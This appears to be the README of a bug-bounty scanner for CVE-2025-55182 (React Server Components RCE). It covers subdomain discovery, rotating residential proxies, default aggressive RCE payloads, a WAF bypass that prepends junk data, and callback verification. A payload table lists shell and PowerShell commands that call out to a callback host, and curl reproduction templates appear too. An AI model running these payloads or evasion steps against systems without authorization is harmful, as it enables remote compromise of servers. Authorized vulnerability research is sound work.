# React2Shell Scanner

**Version:** v2.26.0 | **Updated:** December 2025

Comprehensive scanner for CVE-2025-55182 (React Server Components RCE). Includes active RCE payload testing, OS fingerprinting, WAF bypass, callback verification, automatic NVD CVE correlation, and proxy IP tracking.

## Table of Contents

1. [Features](#features)
2. [Prerequisites](#prerequisites)
3. [Installation & Setup](#installation--setup)
4. [Quick Start](#quick-start)
5. [Running Scans](#running-scans)
6. [Understanding Scan Modes](#understanding-scan-modes)
7. [Advanced Features](#advanced-features)
8. [Results & Reporting](#results--reporting)
9. [Troubleshooting](#troubleshooting)
10. [Command Reference](#command-reference)
11. [References](#references)

---

## Features

- 🔥 **Aggressive RCE Payload Testing** - Multiple payload variants (Assetnote, lachlan2k POCs, PowerShell)
- 🎯 **OS Fingerprinting** - Auto-detects Windows/Linux, uses appropriate payloads
- 🛡️ **WAF Bypass** - 128KB junk data prepending to evade inspection
- ⚡ **Stop-on-RCE** - Scanning stops immediately when RCE confirmed
- 🔔 **Callback Verification** - Webhook support for definitive proof
- 📊 **NVD CVE Correlation** - Automatic search for related CVEs in National Vulnerability Database
- 📝 **Reproduction Steps** - Full instructions with manual verification process for bug bounty programs
- 🔍 **Subdomain Discovery** - Integrated subfinder and httpx for attack surface mapping
- 🌐 **Proxy IP Tracking** - Captures exit node IP used for each vulnerability detection

---

## Prerequisites

Before starting, ensure you have:

- **Linux VPS** (Ubuntu/Debian recommended)
- **Proxy service** account ([Webshare.io](https://proxy.webshare.io/) recommended)
- **Optional:** NVD API key ([Request here](https://nvd.nist.gov/developers/request-an-api-key))
- **Optional:** Webhook.site URL for callback verification

---

## Installation & Setup

### Step 1: Install Dependencies

```bash
# Update system
sudo apt update

# Install Python 3.8+ and pip
sudo apt install python3 python3-pip python3-venv -y

# Install Go 1.24+
sudo rm -rf /usr/local/go
cd /tmp
wget https://go.dev/dl/go1.24.11.linux-amd64.tar.gz
sudo tar -C /usr/local -xzf go1.24.11.linux-amd64.tar.gz
rm go1.24.11.linux-amd64.tar.gz

# Update PATH
echo 'export PATH=$PATH:/usr/local/go/bin:~/go/bin' >> ~/.bashrc
source ~/.bashrc

# Install Go tools
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest

# Install jq and screen
sudo apt install jq screen git -y
```

### Step 2: Setup Project

```bash
# Clone repository
git clone https://github.com/apskis/React2Shell.git
cd React2Shell

# Create virtual environment
python3 -m venv venv
source venv/bin/activate

# Install dependencies
pip install -r requirements.txt

# Make scripts executable
chmod +x *.py *.sh
```

### Step 3: Configure Screen (Recommended for Long Scans)

Screen keeps scans running after disconnecting from SSH. **Highly recommended** for production scans:

**Create screen configuration file:**
```bash
cat > ~/.screenrc << 'EOF'
# Enable scrollback buffer (useful for reviewing scan output)
defscrollback 10000

# Automatically detach on hangup (keeps session alive)
autodetach on

# Enable visual bell instead of beep
vbell off
EOF
```

**Common screen commands:**
```bash
# Start new session with name
screen -S scan-session

# List all sessions
screen -ls

# Reattach to session
screen -r scan-session

# Reattach even if attached elsewhere
screen -dr scan-session

# Detach from current session: Ctrl+A, then D
```

### Step 4: Configure API Credentials

#### Proxy (REQUIRED)

Get credentials from [Webshare.io](https://proxy.webshare.io/):
1. Dashboard → Proxy List → Rotating Residential
2. Copy username and password

**Set environment variable:**
```bash
export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"' >> ~/.bashrc
source ~/.bashrc
```

**Important:** Don't use `sudo` - it doesn't preserve environment variables.

#### NVD API Key (Optional)

The scanner automatically performs CVE correlation by searching the NVD (National Vulnerability Database) for related vulnerabilities based on detected technologies (React version, Next.js version, React Server Components).

Get free API key from [NVD](https://nvd.nist.gov/developers/request-an-api-key):

**Set environment variable:**
```bash
export NVD_API_KEY="your-api-key-here"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export NVD_API_KEY="your-api-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**How it works:**
- **With API key**: Scanner performs live NVD API queries for each vulnerable target, searching for CVEs related to detected React/Next.js versions and technologies. Results include CVSS scores, descriptions, and references. Higher rate limits (0.6s delay).
- **Without API key**: Uses local CVE database only (fallback mode). Lower rate limits (6s delay) if attempting API calls.

**What gets searched:**
- React version-specific CVEs (e.g., "React 19.0.0")
- Next.js version-specific CVEs (e.g., "Next.js 14.1.0")
- React Server Components vulnerabilities
- General React/Next.js security advisories

Results are saved in the enriched report file (`*_enriched.json`) with CVE details, severity ratings, and affected target counts.

#### Callback URL (Recommended for RCE Verification)

1. Go to https://webhook.site
2. Copy your unique URL
3. Set environment variable:

```bash
export CALLBACK_URL="https://webhook.site/YOUR-ID"
```

**Make it persistent:**
```bash
echo 'export CALLBACK_URL="https://webhook.site/YOUR-ID"' >> ~/.bashrc
source ~/.bashrc
```

**What to look for:** When RCE is successful, your webhook receives `GET /YOUR-ID?r=11111`. The `r=11111` proves the server executed `$((41*271))`.

---

## Quick Start

```bash
# Start screen session (recommended)
screen -S scan-session
source venv/bin/activate

# Create target file
echo "target.com" > domains.txt

# Run aggressive scan (default)
./fast_scan.sh domains.txt program-name

# Detach from screen: Ctrl+A, then D
# Reattach later: screen -r scan-session
```

---

## Running Scans

### Basic Scan Workflow

1. **Start a screen session** (recommended for long scans):
   ```bash
   screen -S scan-session
   ```

2. **Activate virtual environment**:
   ```bash
   source venv/bin/activate
   ```

3. **Create target file**:
   ```bash
   echo "target.com" > domains.txt
   # Or add multiple domains, one per line
   ```

4. **Run the scan**:
   ```bash
   # Full aggressive scan (default) - RCE payloads enabled
   # Note: CALLBACK_URL env var is automatically used if set
   ./fast_scan.sh domains.txt program-name
   ```

5. **Detach from screen** (if running long scan):
   - Press `Ctrl+A`, then `D` to detach
   - Reattach later: `screen -r scan-session`

### Scan Options

**Safe mode** (indicator-only, no RCE execution):
```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**With explicit callback URL** (overrides env var if set):
```bash
./fast_scan.sh domains.txt program-name --callback "https://webhook.site/YOUR-ID"
```

**Re-scanning with cached results** (skip expensive discovery):

The scanner saves intermediate results from each scan stage. You can re-scan using these cached files to:
- **Save time**: Skip expensive subdomain enumeration and tech detection
- **Test different scan modes**: Re-run with different RCE payload options without re-discovering targets
- **Update results**: Re-scan after targets update their React versions or configurations
- **Debug issues**: Re-test specific targets after fixing scanner bugs or adding new payloads

**What gets cached:**
- `{program}_subs.txt` - Discovered subdomains from subfinder
- `{program}_httpx.json` - Tech detection results (React/Next.js sites)
- `{program}_react.txt` - Filtered React/Next.js endpoints ready for scanning

**Option 1: `--use-react` (Skip subfinder + httpx)**

This is the **fastest re-scan option**. It skips both subdomain enumeration and tech detection, using the cached React endpoints file directly.

**What it does:**
1. ✅ **Skips**: Subfinder subdomain enumeration (Step 1)
2. ✅ **Skips**: httpx tech detection (Step 2)
3. ✅ **Uses**: Cached React endpoints from `{program}_react.txt`
4. ✅ **Runs**: React2Shell scanner (Step 3)
5. ✅ **Runs**: CVE correlation (Step 4)
6. ✅ **Runs**: Report generation (Step 5)

**Time savings:** Typically saves 60-90% of scan time (subfinder + httpx can take hours for large programs)

**Usage:**
```bash
# Auto-detect cached file from scan folder (recommended)
./fast_scan.sh program-name --use-react -o program-name-scan

# Explicit file path
./fast_scan.sh program-name --use-react program-name-scan/program-name_react.txt -o program-name-scan
```

**When to use:**
- Re-testing with different RCE payload options (e.g., adding callback URL, trying WAF bypass)
- Re-scanning after updating scanner code or payloads
- Testing safe mode vs aggressive mode on same targets
- Quick verification after target updates (React version changes, patches)

**Output files:** Results are timestamped to preserve history:
- `{program}_re-scan_results_20251208_143022.json`
- `{program}_re-scan_cve_enriched_20251208_143022.json`
- `{program}_re-scan_reports_20251208_143022/`

**Option 2: `--use-subs` (Skip subfinder only)**

This option skips only subdomain enumeration but re-runs tech detection. Useful when you want to refresh the React endpoint list.

**What it does:**
1. ✅ **Skips**: Subfinder subdomain enumeration (Step 1)
2. ✅ **Uses**: Cached subdomains from `{program}_subs.txt`
3. ✅ **Runs**: httpx tech detection (Step 2) - **re-detects React/Next.js sites**
4. ✅ **Runs**: React2Shell scanner (Step 3)
5. ✅ **Runs**: CVE correlation (Step 4)
6. ✅ **Runs**: Report generation (Step 5)

**Time savings:** Saves subfinder time (typically 30-50% of total scan time)

**Usage:**
```bash
# Auto-detect cached file from scan folder
./fast_scan.sh program-name --use-subs -o program-name-scan

# Explicit file path
./fast_scan.sh program-name --use-subs program-name-scan/program-name_subs.txt -o program-name-scan
```

**When to use:**
- Targets may have updated their React/Next.js versions since last scan
- You want to refresh the React endpoint list (new deployments, new subdomains)
- Subfinder results are still valid but tech detection needs updating
- Testing different httpx tech detection options

**Output files:** Results are timestamped to preserve history (same as `--use-react`)

**Comparison:**

| Option | Subfinder | httpx Tech Detection | React Scanner | Use Case |
|--------|-----------|---------------------|---------------|----------|
| Full scan | ✅ Runs | ✅ Runs | ✅ Runs | Initial discovery |
| `--use-subs` | ⏭ Skipped | ✅ Runs | ✅ Runs | Refresh React endpoints |
| `--use-react` | ⏭ Skipped | ⏭ Skipped | ✅ Runs | Fastest re-scan |

**Example workflow:**

```bash
# Day 1: Initial full scan
./fast_scan.sh google_domains.txt google-ai
# Creates: google-ai-scan/ with all cached files

# Day 2: Re-scan with callback URL (fast - uses cached React endpoints)
export CALLBACK_URL="https://webhook.site/YOUR-ID"
./fast_scan.sh google-ai --use-react -o google-ai-scan
# Creates: google-ai-scan/google-ai_re-scan_results_TIMESTAMP.json

# Day 3: Re-scan in safe mode (no RCE payloads)
./fast_scan.sh google-ai --use-react -o google-ai-scan --safe-mode
# Creates: google-ai-scan/google-ai_re-scan_results_TIMESTAMP.json

# Day 4: Refresh React endpoints (targets may have updated)
./fast_scan.sh google-ai --use-subs -o google-ai-scan
# Re-runs httpx, creates new React endpoints list
```

**Important notes:**
- Cached files are auto-detected from the `-o` output folder if you don't specify a file path
- Re-scan results are timestamped to preserve history (original results are never overwritten)
- You can still use all other options (callback URL, safe mode, threads, etc.) with re-scanning
- Re-scanning still requires the `PROXY` environment variable (scanner still needs proxy for RCE testing)

**Single target testing:**
```bash
# Create single-target file
echo "https://target.com" > single.txt

# Run aggressive scan
python3 react_scanner_proxy.py -f single.txt --proxy "$PROXY" --callback "$CALLBACK_URL" -o result.json
```

### Checking Results

```bash
# View all RCE confirmed targets
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true)'

# Get key details
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true) | {url, payload: .rce_test.payload_used, endpoint: .rce_test.successful_endpoint}'
```

**Important Notes:**
- If `CALLBACK_URL` is set as an environment variable (from Initial Setup), aggressive mode will **automatically use it** for RCE verification. No need to specify `--callback` unless you want to override it.
- Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.

---

## Understanding Scan Modes

### Aggressive Mode (Default)

Sends RCE payloads to confirm vulnerability:

```bash
./fast_scan.sh domains.txt program-name
```

**Automatic Callback Usage:** If `CALLBACK_URL` is set as an environment variable (configured in Initial Setup), aggressive mode will **automatically use it** for RCE verification. You don't need to specify `--callback` unless you want to override the environment variable.

**What it does:**
1. OS fingerprints target (Windows/Linux)
2. Sends appropriate payloads (Unix shell / PowerShell)
3. Checks for RCE confirmation (X-Action-Redirect header, response body, callback if configured)
4. If RCE confirmed → stops scanning, reports immediately
5. If not confirmed → continues with indicator-based detection

**Output on RCE confirmation:**
```
================================================================================
[!!! RCE CONFIRMED !!!] https://target.com
================================================================================

  TARGET DETAILS:
  ---------------
  URL: https://target.com
  Payload: unix_shell
  Endpoint: /_next/rsc
  OS Detected: linux
  Verification Method: x-action-redirect

  REQUEST DETAILS:
  ----------------
  Method: POST
  Full URL: https://target.com/_next/rsc
  Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

  Headers Sent:
    Content-Type: multipart/form-data; boundary=...
    Next-Action: x
    Accept: */*

  CURL COMMAND (for reproduction):
  ---------------------------------
  curl -X POST 'https://target.com/_next/rsc' \
    -H 'Content-Type: multipart/form-data; boundary=...' \
    -H 'Next-Action: x' \
    --data-raw '...'

================================================================================
[SCANNING STOPPED] - Target confirmed vulnerable
================================================================================

[!] Full reproduction steps saved to results JSON
[!] See 'reproduction_steps' field for bug bounty report
```

### Safe Mode (Indicator-Only)

No code execution, just detects indicators:

```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**What it checks:**
- React/Next.js version detection
- RSC endpoint discovery
- Flight protocol markers
- Server Actions detection
- WAF protection
- Package.json exposure

---

## Advanced Features

### Payload Variants

The scanner tries multiple payload variants based on OS:

| Payload | OS | Command |
|---------|-----|---------|
| `unix_shell` | Linux | `sh -c "result=$((41*271)); curl -s <callback>?r=$result"` |
| `windows_powershell` | Windows | `powershell -c "$r=41*271; Invoke-WebRequest -Uri '<callback>?r=$r'"` |
| `lachlan_simple` | Both | Flight protocol exploitation via Function constructor |
| `webpack_gadget` | Both | Webpack-specific gadget chain |

**Verification:** All payloads calculate `41 * 271 = 11111`. This result appears in:
- `X-Action-Redirect` header
- Response body
- Callback URL parameter (`?r=11111`)

### Proxy IP Tracking (v2.25.0)

When a vulnerability is detected, the scanner automatically captures the proxy IP (exit node) that was used to initiate the payload request. This information is included in:

- **JSON Results**: `request_details.proxy_ip` field contains the exit node IP address
- **Console Output**: Displayed in the RCE confirmation banner under "REQUEST DETAILS"
- **Tracking**: Useful for correlating detections with specific proxy IPs for analysis

**Note:** The proxy IP is captured for your tracking purposes only. It is **not** included in the reproduction steps (which are designed for bug bounty programs to reproduce on their own infrastructure without proxy requirements).

**Example:**
```json
{
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "proxy_ip": "203.0.113.42"
  }
}
```

### WAF Bypass

If initial payload is blocked (403), scanner automatically tries WAF bypass:

```
[Original payload] → 403 Blocked
[128KB junk + payload] → Success (WAF inspection buffer exceeded)
```

The junk data consists of random alphanumeric characters prepended to the payload body.

### Callback Verification

For definitive RCE proof, use a callback URL. See [Step 4: Configure API Credentials](#step-4-configure-api-credentials) for setup instructions.

### CVE Correlation (Automatic)

The scanner automatically correlates scan findings with known CVEs from the NVD (National Vulnerability Database). This feature is **enabled by default** and runs after vulnerabilities are detected.

**How it works:**
1. After detecting vulnerabilities, the scanner analyzes detected technologies (React version, Next.js version, RSC endpoints)
2. Queries NVD API (if `NVD_API_KEY` is set) or uses local CVE database
3. Searches for related CVEs based on:
   - Detected React version (e.g., "React 19.0.0")
   - Detected Next.js version (e.g., "Next.js 14.1.0")
   - React Server Components indicators
   - General React/Next.js security advisories
4. Returns CVE details including:
   - CVE ID and description
   - CVSS severity scores
   - Published dates
   - Reference links

**Output:**
- Console output shows related CVEs found with severity ratings
- Enriched report file (`*_enriched.json`) contains full CVE details
- CVE summary with affected target counts

**Example output:**
```
CVE CORRELATION
============================================================
[+] Using NVD API key for enhanced lookups

Related CVEs Found: 3
  [CRITICAL] CVE-2025-55182 - 5 target(s)
       React Server Components RCE via malicious RSC payload...
  [HIGH] CVE-2024-34350 - 3 target(s)
       Next.js Server Actions redirect bypass...
```

**Note:** CVE correlation can be disabled with `--no-correlate` flag, but it's recommended to keep it enabled for comprehensive vulnerability assessment.

---

## Results & Reporting

### Output Files

All files in `{program}-scan/` folder:

| File | Description |
|------|-------------|
| `{program}_subs.txt` | Discovered subdomains |
| `{program}_httpx.json` | Tech detection results |
| `{program}_react.txt` | Filtered React/Next.js URLs |
| `{program}_results.json` | **Main results with RCE confirmation** |
| `{program}_cve_enriched.json` | **CVE-enriched results with NVD search data** (includes related CVEs, CVSS scores, references) |
| `{program}_reports/` | Bug bounty reports |

### Results JSON Structure

```json
{
  "url": "https://target.com",
  "rce_confirmed": true,
  "confidence": "critical",
  "confidence_score": 100,
  "rce_test": {
    "rce_confirmed": true,
    "payload_used": "unix_shell",
    "successful_endpoint": "/_next/rsc",
    "os_detected": {"os": "linux", "confidence": "high"}
  },
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "body": "...",
    "response_status": 200,
    "response_headers": {...},
    "proxy_ip": "203.0.113.42"
  },
  "curl_command": "curl -X POST ...",
  "reproduction_steps": "... (full analyst guide) ..."
}
```

### Bug Bounty Reporting

#### For RCE Confirmed Findings

The `reproduction_steps` field in results JSON contains a complete analyst guide:

1. **Vulnerability explanation** - CVE-2025-55182, affected versions
2. **Manual verification process** - Step-by-step instructions for program to reproduce
3. **Callback setup** - webhook.site instructions
4. **Request details** - headers, payload, expected result
5. **Curl command** - ready to copy/paste
6. **Verification checklist** - What to look for to confirm exploitation
7. **Impact statement** - CVSS 10.0, attack scenarios
8. **Remediation** - upgrade instructions

**Note:** The `proxy_ip` field in `request_details` captures the exit node IP that was used to initiate the payload. This is included for your tracking purposes but is not part of the reproduction steps (which are for the bug bounty program to reproduce on their own infrastructure).

#### Evidence to Collect

1. Screenshot of RCE confirmation output
2. Screenshot of webhook.site showing callback
3. The curl command from results
4. Response headers (especially `X-Action-Redirect`)

---

## Troubleshooting

### "PROXY not set" error
```bash
export PROXY="http://user:pass@p.webshare.io:80"
# Don't use sudo - it doesn't preserve env vars
```

### SSL/Certificate errors
```bash
# For internal domains with custom CA
./fast_scan.sh domains.txt name --ca-cert /path/to/ca.pem
```

### Scan running slow
```bash
# Reduce threads
./fast_scan.sh domains.txt name -t 20

# Skip CVE correlation
./fast_scan.sh domains.txt name --no-correlate
```

### RCE not confirming but indicators found
- Target may have patched version
- WAF may be blocking (try manually with WAF bypass)
- Verify callback URL is set correctly if using callback verification

---

## Command Reference

### fast_scan.sh

```
Usage: ./fast_scan.sh DOMAINS_FILE OUTPUT_PREFIX [OPTIONS]
       ./fast_scan.sh OUTPUT_PREFIX --use-react FILE -o SCAN_FOLDER [OPTIONS]

Options:
  -p, --proxy URL       Proxy URL (or set PROXY env var)
  -t, --threads N       Number of threads (default: 50)
  -o, --output DIR      Output directory
  -d, --depth N         Subdomain depth (1-5)
  -l, --log             Enable logging
  --ca-cert FILE        Custom CA certificate
  --no-correlate        Disable CVE correlation

Aggressive Mode Options (v2.23.0):
  --callback URL        Webhook for RCE verification (or set CALLBACK_URL env var)
  --safe-mode           Indicator-only (no RCE testing)
  --no-payload-test     Disable RCE payloads
  --no-waf-bypass       Disable WAF bypass

Cache Options:
  --use-react [FILE]    Skip discovery, use cached React endpoints
  --use-subs [FILE]     Skip subfinder, use cached subdomains
```

### react_scanner_proxy.py

```
Usage: python3 react_scanner_proxy.py -f TARGETS [OPTIONS]

Required:
  -f, --file FILE       Target URLs file

Options:
  --proxy URL           Proxy URL
  -o, --output FILE      Output JSON file
  -v, --verbose         Verbose output
  -t, --threads N       Threads (default: 5)
  --timeout N           Timeout seconds (default: 20)

Aggressive Mode (default ON):
  --callback URL        Webhook for RCE verification (or CALLBACK_URL env)
  --safe-mode           Disable all active testing
  --no-payload-test     Disable RCE payloads only
  --no-waf-bypass       Disable WAF bypass only
  --no-cve-correlation  Disable CVE correlation
```

---

## Important Notes

- **Automatic Callback Usage**: If `CALLBACK_URL` is set as an environment variable, aggressive mode will automatically use it for RCE verification. No need to specify `--callback` unless you want to override it.
- **Screen Sessions**: Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.
- **Ethical Use**: The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Assetnote Scanner](https://github.com/assetnote/react2shell-scanner)
- [lachlan2k POCs](https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc)

---

## License

See LICENSE file for details.

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.
